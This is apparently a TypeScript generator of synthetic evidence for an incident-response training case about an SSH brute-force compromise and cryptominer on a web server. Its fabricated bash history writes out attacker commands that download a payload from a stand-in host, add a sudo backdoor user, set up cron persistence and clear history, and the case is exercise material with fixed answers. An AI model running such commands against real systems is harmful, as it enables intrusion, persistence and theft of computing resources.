// Evidence for the "Who's mining on web-prod-01?" case.
//
// The logs are generated from a fixed seed, so every learner sees exactly the
// same evidence and the answers never change. All IP addresses come from the
// ranges reserved for documentation (192.0.2.0/24, 198.51.100.0/24,
// 203.0.113.0/24) or private ranges, so none of them belong to anyone real.

export const HOST = 'web-prod-01';
export const ATTACKER_IP = '198.51.100.23';
export const SECOND_IP = '203.0.113.140';
export const NOISY_IP = '192.0.2.77';
export const CI_IP = '10.20.8.30';
export const ADMIN_IP = '10.20.4.15';
export const MINER_PATH = '/tmp/.x/kswapd0';
export const NEW_USER = 'sysbackup';

/** A file that exists but can't be printed (like a real binary). */
export const BINARY = '\u0000BINARY';

export interface Evidence {
  files: Record<string, string>;
  /** Log lines with their source, for the SIEM. */
  logs: { sourcetype: 'linux_secure' | 'syslog'; t: number; raw: string }[];
}

// ─── Helpers ────────────────────────────────────────────────────────────────

function mulberry32(seed: number) {
  return () => {
    seed |= 0;
    seed = (seed + 0x6d2b79f5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}

const DAY = 86400;
const H = 3600;
const M = 60;
/** Seconds since Nov 13 00:00:00. */
const at = (day: 13 | 14, h: number, m: number, s = 0) => (day - 13) * DAY + h * H + m * M + s;

const pad = (n: number) => String(n).padStart(2, '0');
function stamp(t: number) {
  const day = 13 + Math.floor(t / DAY);
  const r = t % DAY;
  return `Nov ${day} ${pad(Math.floor(r / H))}:${pad(Math.floor((r % H) / M))}:${pad(r % M)}`;
}

// ─── Generator ──────────────────────────────────────────────────────────────

let cached: Evidence | null = null;

export function getEvidence(): Evidence {
  if (cached) return cached;

  const rnd = mulberry32(20261114);
  const int = (a: number, b: number) => a + Math.floor(rnd() * (b - a + 1));
  const pick = <T,>(xs: T[]) => xs[Math.floor(rnd() * xs.length)];

  type Src = 'linux_secure' | 'syslog';
  const lines: { t: number; seq: number; src: Src; text: string }[] = [];
  let seq = 0;
  const add = (src: Src, t: number, proc: string, msg: string) =>
    lines.push({ t, seq: seq++, src, text: `${stamp(t)} ${HOST} ${proc}: ${msg}` });
  const auth = (t: number, proc: string, msg: string) => add('linux_secure', t, proc, msg);
  const sys = (t: number, proc: string, msg: string) => add('syslog', t, proc, msg);

  // PIDs are placeholders until the lines are sorted, so they rise with time
  // the way they do on a real server.
  let pidKey = 0;
  const nextPid = (name?: string) => `\u0001${name ?? 'p' + pidKey++}\u0001`;
  const port = () => int(32768, 60999);
  let sessionNo = 410;

  const END = at(14, 9, 45, 0);

  // ── Normal: CI pipeline deploys with an SSH key every 30 minutes ─────────
  const ciSession = (t: number) => {
    const p = nextPid();
    const pt = port();
    const sn = ++sessionNo;
    auth(t, `sshd[${p}]`, `Accepted publickey for deploy from ${CI_IP} port ${pt} ssh2: ED25519 SHA256:k3Vq8u2mJxQ0yZp6tN1aR4sW9cE7fH5bL2dG8oX1iUw`);
    auth(t, `sshd[${p}]`, `pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)`);
    auth(t, 'systemd-logind[598]', `New session ${sn} of user deploy.`);
    sys(t, 'systemd[1]', `Started Session ${sn} of User deploy.`);
    const end = t + int(28, 75);
    auth(end, `sshd[${p}]`, `Received disconnect from ${CI_IP} port ${pt}:11: disconnected by user`);
    auth(end, `sshd[${p}]`, `Disconnected from user deploy ${CI_IP} port ${pt}`);
    auth(end, `sshd[${p}]`, `pam_unix(sshd:session): session closed for user deploy`);
    auth(end, 'systemd-logind[598]', `Session ${sn} logged out. Waiting for processes to exit.`);
    auth(end, 'systemd-logind[598]', `Removed session ${sn}.`);
  };
  for (const day of [13, 14] as const) {
    for (let h = 6; h < 22; h++) {
      for (const m of [0, 30]) {
        const t = at(day, h, m, int(2, 40));
        if (t < END - 120) ciSession(t);
      }
    }
  }

  // ── Normal: the sysadmin, alice, logs in from the office VPN ─────────────
  const aliceSession = (start: number, minutes: number, commands: string[], name?: string) => {
    const p = nextPid(name);
    const pt = port();
    const sn = ++sessionNo;
    auth(start, `sshd[${p}]`, `Accepted publickey for alice from ${ADMIN_IP} port ${pt} ssh2: ED25519 SHA256:Zx7cP1nM4qL8tR2vB6yH0kD3fS9wJ5aE1gU7iO2mNcA`);
    auth(start, `sshd[${p}]`, `pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)`);
    auth(start, 'systemd-logind[598]', `New session ${sn} of user alice.`);
    sys(start, 'systemd[1]', `Started Session ${sn} of User alice.`);
    commands.forEach((cmd, i) => {
      const t = start + 90 + i * int(60, 240);
      auth(t, 'sudo', `   alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=${cmd}`);
      auth(t, 'sudo', `pam_unix(sudo:session): session opened for user root(uid=0) by alice(uid=1000)`);
      auth(t + int(1, 20), 'sudo', `pam_unix(sudo:session): session closed for user root`);
    });
    const end = start + minutes * M;
    if (end < END) {
      auth(end, `sshd[${p}]`, `Received disconnect from ${ADMIN_IP} port ${pt}:11: disconnected by user`);
      auth(end, `sshd[${p}]`, `Disconnected from user alice ${ADMIN_IP} port ${pt}`);
      auth(end, `sshd[${p}]`, `pam_unix(sshd:session): session closed for user alice`);
      auth(end, 'systemd-logind[598]', `Session ${sn} logged out. Waiting for processes to exit.`);
      auth(end, 'systemd-logind[598]', `Removed session ${sn}.`);
    }
  };
  aliceSession(at(13, 9, 12, 7), 53, ['/usr/bin/apt update', '/usr/bin/apt upgrade -y', '/usr/bin/systemctl restart nginx']);
  aliceSession(at(13, 14, 31, 44), 12, ['/usr/bin/journalctl -u app --since today']);
  aliceSession(at(14, 9, 41, 18), 30, ['/usr/bin/top -b -n 1', '/usr/bin/ps aux'], 'alice-0941');

  // ── Normal: scheduled jobs ───────────────────────────────────────────────
  for (let t = at(13, 0, 17); t < END; t += H) {
    const p = nextPid();
    auth(t, `CRON[${p}]`, 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)');
    sys(t, `CRON[${p}]`, '(root) CMD (   cd / && run-parts --report /etc/cron.hourly)');
    auth(t + 1, `CRON[${p}]`, 'pam_unix(cron:session): session closed for user root');
  }
  for (let t = at(13, 0, 5); t < END; t += 10 * M) {
    const p = nextPid();
    sys(t, `CRON[${p}]`, '(root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)');
  }
  for (const day of [13, 14] as const) {
    const t = at(day, 6, 25);
    sys(t, 'systemd[1]', 'Starting Daily apt upgrade and clean activities...');
    sys(t + 41, 'systemd[1]', 'apt-daily-upgrade.service: Deactivated successfully.');
    sys(t + 41, 'systemd[1]', 'Finished Daily apt upgrade and clean activities.');
    const t2 = at(day, 0, 0, 3);
    sys(t2, 'systemd[1]', 'Starting Rotate log files...');
    sys(t2 + 2, 'systemd[1]', 'logrotate.service: Deactivated successfully.');
    sys(t2 + 2, 'systemd[1]', 'Finished Rotate log files.');
  }

  // ── Background noise: internet scanners trying common usernames ──────────
  const failRoot = (t: number, ip: string, p: string, pt: number) => {
    auth(t, `sshd[${p}]`, `pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=${ip}  user=root`);
    auth(t + 2, `sshd[${p}]`, `Failed password for root from ${ip} port ${pt} ssh2`);
  };
  const failInvalid = (t: number, ip: string, user: string, p: string, pt: number) => {
    auth(t, `sshd[${p}]`, `Invalid user ${user} from ${ip} port ${pt}`);
    auth(t + 2, `sshd[${p}]`, `Failed password for invalid user ${user} from ${ip} port ${pt} ssh2`);
    auth(t + 3, `sshd[${p}]`, `Connection closed by invalid user ${user} ${ip} port ${pt} [preauth]`);
  };
  const scanUsers = ['admin', 'test', 'user', 'oracle', 'ubuntu', 'postgres', 'git', 'ftpuser', 'pi', 'guest', 'support', 'mysql', 'jenkins', 'hadoop'];
  const scanners = [
    '203.0.113.9', '203.0.113.52', '203.0.113.201', '198.51.100.7', '198.51.100.88', '198.51.100.161',
    '192.0.2.14', '192.0.2.130', '192.0.2.203', '203.0.113.77', '198.51.100.212', '192.0.2.45',
  ];
  for (const ip of scanners) {
    const bursts = int(1, 3);
    for (let b = 0; b < bursts; b++) {
      let t = int(0, END - 2 * H);
      const n = int(4, 22);
      for (let i = 0; i < n; i++) {
        const p = nextPid();
        const pt = port();
        if (rnd() < 0.35) failRoot(t, ip, p, pt);
        else failInvalid(t, ip, pick(scanUsers), p, pt);
        t += int(3, 25);
      }
    }
  }

  // ── The red herring: one IP hammers root all night and never gets in ─────
  {
    let t = at(13, 21, 4, 11);
    const stop = at(14, 5, 38, 0);
    let p = nextPid();
    let tries = 0;
    while (t < stop) {
      const pt = port();
      failRoot(t, NOISY_IP, p, pt);
      tries++;
      if (tries % 6 === 0) {
        auth(t + 3, `sshd[${p}]`, `error: maximum authentication attempts exceeded for root from ${NOISY_IP} port ${pt} ssh2 [preauth]`);
        auth(t + 3, `sshd[${p}]`, `Disconnecting authenticating user root ${NOISY_IP} port ${pt}: Too many authentication failures [preauth]`);
        p = nextPid();
      }
      t += int(38, 74);
    }
  }

  // ── The attack ───────────────────────────────────────────────────────────
  const success = at(14, 3, 7, 52);
  {
    // A quick look for easy usernames, then a password list against "deploy".
    let t = at(14, 2, 41, 9);
    for (const u of ['admin', 'test', 'ubuntu', 'oracle']) {
      failInvalid(t, ATTACKER_IP, u, nextPid(), port());
      t += int(2, 6);
    }
    let p = nextPid();
    let i = 0;
    while (t < success - 12) {
      const pt = port();
      auth(t, `sshd[${p}]`, `pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=${ATTACKER_IP}  user=deploy`);
      auth(t + 2, `sshd[${p}]`, `Failed password for deploy from ${ATTACKER_IP} port ${pt} ssh2`);
      i++;
      if (i % 3 === 0) {
        auth(t + 3, `sshd[${p}]`, `Connection closed by authenticating user deploy ${ATTACKER_IP} port ${pt} [preauth]`);
        p = nextPid();
      }
      t += int(5, 13);
    }
  }
  const atkPid = nextPid();
  const atkPort = 52011;
  const sn1 = ++sessionNo;
  auth(success, `sshd[${atkPid}]`, `Accepted password for deploy from ${ATTACKER_IP} port ${atkPort} ssh2`);
  auth(success, `sshd[${atkPid}]`, 'pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)');
  auth(success, 'systemd-logind[598]', `New session ${sn1} of user deploy.`);
  sys(success, 'systemd[1]', `Started Session ${sn1} of User deploy.`);

  const sudoDeploy = (t: number, pwd: string, cmd: string) => {
    auth(t, 'sudo', `  deploy : TTY=pts/1 ; PWD=${pwd} ; USER=root ; COMMAND=${cmd}`);
    auth(t, 'sudo', 'pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)');
    auth(t + 1, 'sudo', 'pam_unix(sudo:session): session closed for user root');
  };
  sudoDeploy(at(14, 3, 8, 40), '/home/deploy', '/usr/bin/id');
  sudoDeploy(at(14, 3, 11, 2), '/tmp/.x', `/usr/sbin/useradd -m -s /bin/bash ${NEW_USER}`);
  auth(at(14, 3, 11, 2), `useradd[${nextPid('useradd')}]`, `new group: name=${NEW_USER}, GID=1003`);
  auth(at(14, 3, 11, 2), `useradd[${nextPid('useradd')}]`, `new user: name=${NEW_USER}, UID=1003, GID=1003, home=/home/${NEW_USER}, shell=/bin/bash, from=/dev/pts/1`);
  sudoDeploy(at(14, 3, 11, 20), '/tmp/.x', `/usr/bin/passwd ${NEW_USER}`);
  auth(at(14, 3, 11, 31), `passwd[${nextPid()}]`, `pam_unix(passwd:chauthtok): password changed for ${NEW_USER}`);
  sudoDeploy(at(14, 3, 11, 41), '/tmp/.x', `/usr/sbin/usermod -aG sudo ${NEW_USER}`);
  const um = nextPid();
  auth(at(14, 3, 11, 41), `usermod[${um}]`, `add '${NEW_USER}' to group 'sudo'`);
  auth(at(14, 3, 11, 41), `usermod[${um}]`, `add '${NEW_USER}' to shadow group 'sudo'`);
  const ct = nextPid();
  sys(at(14, 3, 12, 55), `crontab[${ct}]`, '(deploy) BEGIN EDIT (deploy)');
  sys(at(14, 3, 12, 55), `crontab[${ct}]`, '(deploy) REPLACE (deploy)');
  sys(at(14, 3, 12, 55), `crontab[${ct}]`, '(deploy) END EDIT (deploy)');
  sys(at(14, 3, 13, 1), 'cron[612]', '(deploy) RELOAD (crontabs/deploy)');
  for (let t = at(14, 3, 15); t < END; t += 5 * M) {
    const p = nextPid();
    auth(t, `CRON[${p}]`, 'pam_unix(cron:session): session opened for user deploy(uid=1001) by (uid=0)');
    sys(t, `CRON[${p}]`, `(deploy) CMD (${MINER_PATH} -c /tmp/.x/config.json >/dev/null 2>&1)`);
    auth(t, `CRON[${p}]`, 'pam_unix(cron:session): session closed for user deploy');
  }
  const out1 = at(14, 3, 16, 40);
  auth(out1, `sshd[${atkPid}]`, `Received disconnect from ${ATTACKER_IP} port ${atkPort}:11: disconnected by user`);
  auth(out1, `sshd[${atkPid}]`, `Disconnected from user deploy ${ATTACKER_IP} port ${atkPort}`);
  auth(out1, `sshd[${atkPid}]`, 'pam_unix(sshd:session): session closed for user deploy');
  auth(out1, 'systemd-logind[598]', `Session ${sn1} logged out. Waiting for processes to exit.`);
  auth(out1, 'systemd-logind[598]', `Removed session ${sn1}.`);

  // The attacker comes back later with the new account, from another IP.
  {
    const t = at(14, 3, 58, 14);
    const p = nextPid();
    const pt = 40112;
    const sn = ++sessionNo;
    auth(t, `sshd[${p}]`, `Accepted password for ${NEW_USER} from ${SECOND_IP} port ${pt} ssh2`);
    auth(t, `sshd[${p}]`, `pam_unix(sshd:session): session opened for user ${NEW_USER}(uid=1003) by (uid=0)`);
    auth(t, 'systemd-logind[598]', `New session ${sn} of user ${NEW_USER}.`);
    sys(t, 'systemd[1]', `Started Session ${sn} of User ${NEW_USER}.`);
    auth(t + 75, 'sudo', `${NEW_USER} : TTY=pts/1 ; PWD=/home/${NEW_USER} ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`);
    auth(t + 75, 'sudo', `pam_unix(sudo:session): session opened for user root(uid=0) by ${NEW_USER}(uid=1003)`);
    auth(t + 76, 'sudo', 'pam_unix(sudo:session): session closed for user root');
    const end = t + 6 * M + 9;
    auth(end, `sshd[${p}]`, `Received disconnect from ${SECOND_IP} port ${pt}:11: disconnected by user`);
    auth(end, `sshd[${p}]`, `Disconnected from user ${NEW_USER} ${SECOND_IP} port ${pt}`);
    auth(end, `sshd[${p}]`, `pam_unix(sshd:session): session closed for user ${NEW_USER}`);
    auth(end, 'systemd-logind[598]', `Session ${sn} logged out. Waiting for processes to exit.`);
    auth(end, 'systemd-logind[598]', `Removed session ${sn}.`);
  }

  lines.sort((a, b) => a.t - b.t || a.seq - b.seq);
  const kept = lines.filter(l => l.t <= END);

  // Give out real PIDs in time order.
  const pids: Record<string, number> = {};
  let cur = 1180;
  for (const l of kept) {
    l.text = l.text.replace(/\u0001([^\u0001]+)\u0001/g, (_, k: string) => {
      if (!(k in pids)) pids[k] = cur += k === 'useradd' ? int(6, 12) : int(2, 9);
      return String(pids[k]);
    });
  }
  const minerPid = pids['useradd'] - 3; // started a moment before useradd ran
  const alicePid = pids['alice-0941'];
  const psPid = cur + int(20, 60);
  const authLog = kept.filter(l => l.src === 'linux_secure').map(l => l.text).join('\n') + '\n';
  const syslog = kept.filter(l => l.src === 'syslog').map(l => l.text).join('\n') + '\n';

  const files: Record<string, string> = {
    '/var/log/auth.log': authLog,
    '/var/log/syslog': syslog,
    '/etc/passwd': [
      'root:x:0:0:root:/root:/bin/bash',
      'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
      'bin:x:2:2:bin:/bin:/usr/sbin/nologin',
      'sys:x:3:3:sys:/dev:/usr/sbin/nologin',
      'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
      'nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin',
      'systemd-network:x:998:998:systemd Network Management:/:/usr/sbin/nologin',
      'sshd:x:105:65534::/run/sshd:/usr/sbin/nologin',
      'alice:x:1000:1000:Alice Mwangi,,,:/home/alice:/bin/bash',
      'deploy:x:1001:1001:CI deploy user,,,:/home/deploy:/bin/bash',
      'analyst:x:1002:1002:SOC analyst,,,:/home/analyst:/bin/bash',
      `${NEW_USER}:x:1003:1003::/home/${NEW_USER}:/bin/bash`,
    ].join('\n') + '\n',
    '/etc/group': [
      'root:x:0:',
      'adm:x:4:syslog,alice',
      'sudo:x:27:alice,deploy,' + NEW_USER,
      'www-data:x:33:',
      'alice:x:1000:',
      'deploy:x:1001:',
      'analyst:x:1002:',
      `${NEW_USER}:x:1003:`,
    ].join('\n') + '\n',
    '/etc/ssh/sshd_config': [
      '# This is the sshd server system-wide configuration file.',
      'Include /etc/ssh/sshd_config.d/*.conf',
      '',
      'Port 22',
      'PermitRootLogin prohibit-password',
      'MaxAuthTries 6',
      'PubkeyAuthentication yes',
      '',
      '# TODO(alice): turn this off once the CI box uses keys everywhere',
      'PasswordAuthentication yes',
      '',
      'KbdInteractiveAuthentication no',
      'UsePAM yes',
      'X11Forwarding no',
      'PrintMotd no',
      'AcceptEnv LANG LC_*',
      'Subsystem sftp /usr/lib/openssh/sftp-server',
    ].join('\n') + '\n',
    '/home/deploy/.bash_history': [
      'cd /srv/app',
      'git log --oneline -5',
      'sudo systemctl restart app',
      'exit',
      'id',
      'whoami',
      'uname -a',
      'cat /proc/cpuinfo | grep "model name" | wc -l',
      'sudo id',
      'cd /tmp',
      'mkdir .x',
      'cd .x',
      `wget -q http://${ATTACKER_IP}:8080/k.tgz`,
      'tar xzf k.tgz',
      'rm k.tgz',
      'chmod +x kswapd0',
      './kswapd0 -c config.json &',
      `sudo useradd -m -s /bin/bash ${NEW_USER}`,
      `sudo passwd ${NEW_USER}`,
      `sudo usermod -aG sudo ${NEW_USER}`,
      `(crontab -l 2>/dev/null; echo "*/5 * * * * ${MINER_PATH} -c /tmp/.x/config.json >/dev/null 2>&1") | crontab -`,
      'unset HISTFILE',
    ].join('\n') + '\n',
    '/home/deploy/.ssh/authorized_keys':
      'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIK3Vq8u2mJxQ0yZp6tN1aR4sW9cE7fH5bL2dG8oX1iUw ci@build-runner\n',
    '/var/spool/cron/crontabs/deploy': [
      '# DO NOT EDIT THIS FILE - edit the master and reinstall.',
      '# (- installed on Sat Nov 14 03:12:55 2026)',
      `*/5 * * * * ${MINER_PATH} -c /tmp/.x/config.json >/dev/null 2>&1`,
    ].join('\n') + '\n',
    '/tmp/.x/kswapd0': BINARY,
    '/tmp/.x/config.json': JSON.stringify({
      autosave: true,
      cpu: { enabled: true, 'max-threads-hint': 100 },
      pools: [{ url: 'mine.cryptopool.example:443', user: '4AxR7...redacted...9fQ', pass: 'web-prod-01', tls: true }],
      'donate-level': 0,
      background: true,
    }, null, 2) + '\n',
    '/home/analyst/ticket.txt': [
      'Ticket INC-20481   Priority: P2   Opened: Sat Nov 14 09:38',
      'Reporter: Alice Mwangi (Infrastructure)',
      '',
      'web-prod-01 has been at 100% CPU since early this morning and the',
      'shop is slow. Nothing was deployed overnight. I grabbed a process',
      'list at 09:45 (ps_aux_0945.txt) but have not touched anything else.',
      'Please find out what is going on.',
    ].join('\n') + '\n',
    '/home/analyst/ps_aux_0945.txt': [
      'USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND',
      'root           1  0.0  0.3 167640 12820 ?        Ss   Nov12   0:09 /sbin/init',
      'root           2  0.0  0.0      0     0 ?        S    Nov12   0:00 [kthreadd]',
      'root          71  0.0  0.0      0     0 ?        S    Nov12   0:01 [kswapd0]',
      'root         412  0.0  0.4  47788 16044 ?        S<s  Nov12   0:03 /lib/systemd/systemd-journald',
      'root         598  0.0  0.2  17224  7932 ?        Ss   Nov12   0:01 /lib/systemd/systemd-logind',
      'root         612  0.0  0.0   6896  2944 ?        Ss   Nov12   0:00 /usr/sbin/cron -f -P',
      'root         701  0.0  0.2  15432  9168 ?        Ss   Nov12   0:00 sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups',
      'root         815  0.0  0.1  55228  5620 ?        Ss   Nov12   0:00 nginx: master process /usr/sbin/nginx',
      'www-data     816  0.4  0.2  55860  9120 ?        S    Nov12   6:12 nginx: worker process',
      'www-data     817  0.4  0.2  55860  9064 ?        S    Nov12   6:03 nginx: worker process',
      'app          903  1.2  6.1 1203316 248812 ?      Ssl  Nov12  21:40 node /srv/app/server.js',
      `deploy     ${String(minerPid).padStart(5)}  398 31.4 2484652 1275300 ?     Ssl  03:10 1633:10 /tmp/.x/kswapd0 -c config.json`,
      `root       ${String(alicePid).padStart(5)}  0.0  0.2  17424 10984 ?        Ss   09:41   0:00 sshd: alice [priv]`,
      `alice      ${String(alicePid + 2).padStart(5)}  0.0  0.1  17424  6412 ?        S    09:41   0:00 sshd: alice@pts/0`,
      `alice      ${String(alicePid + 3).padStart(5)}  0.0  0.1   8780  5432 pts/0    Ss   09:41   0:00 -bash`,
      `root       ${String(psPid).padStart(5)}  0.0  0.1  11488  4924 pts/0    S+   09:45   0:00 sudo ps aux`,
      `root       ${String(psPid + 1).padStart(5)}  0.0  0.0  10072  3612 pts/0    R+   09:45   0:00 ps aux`,
    ].join('\n') + '\n',
  };

  cached = {
    files,
    logs: kept.map(l => ({ sourcetype: l.src, t: l.t, raw: l.text })),
  };
  return cached;
}

/** Answers that come from counting the generated logs. */
export function countedFacts() {
  const authLog = getEvidence().files['/var/log/auth.log'].split('\n');
  const attackerFailures = authLog.filter(l => l.includes('Failed password') && l.includes(`from ${ATTACKER_IP} `)).length;
  return { attackerFailures, authLines: authLog.length - 1 };
}

/** Seconds-since-Nov-13 to a Date in 2026, for the SIEM's time column. */
export function toDate(t: number) {
  return new Date(Date.UTC(2026, 10, 13) + t * 1000);
}
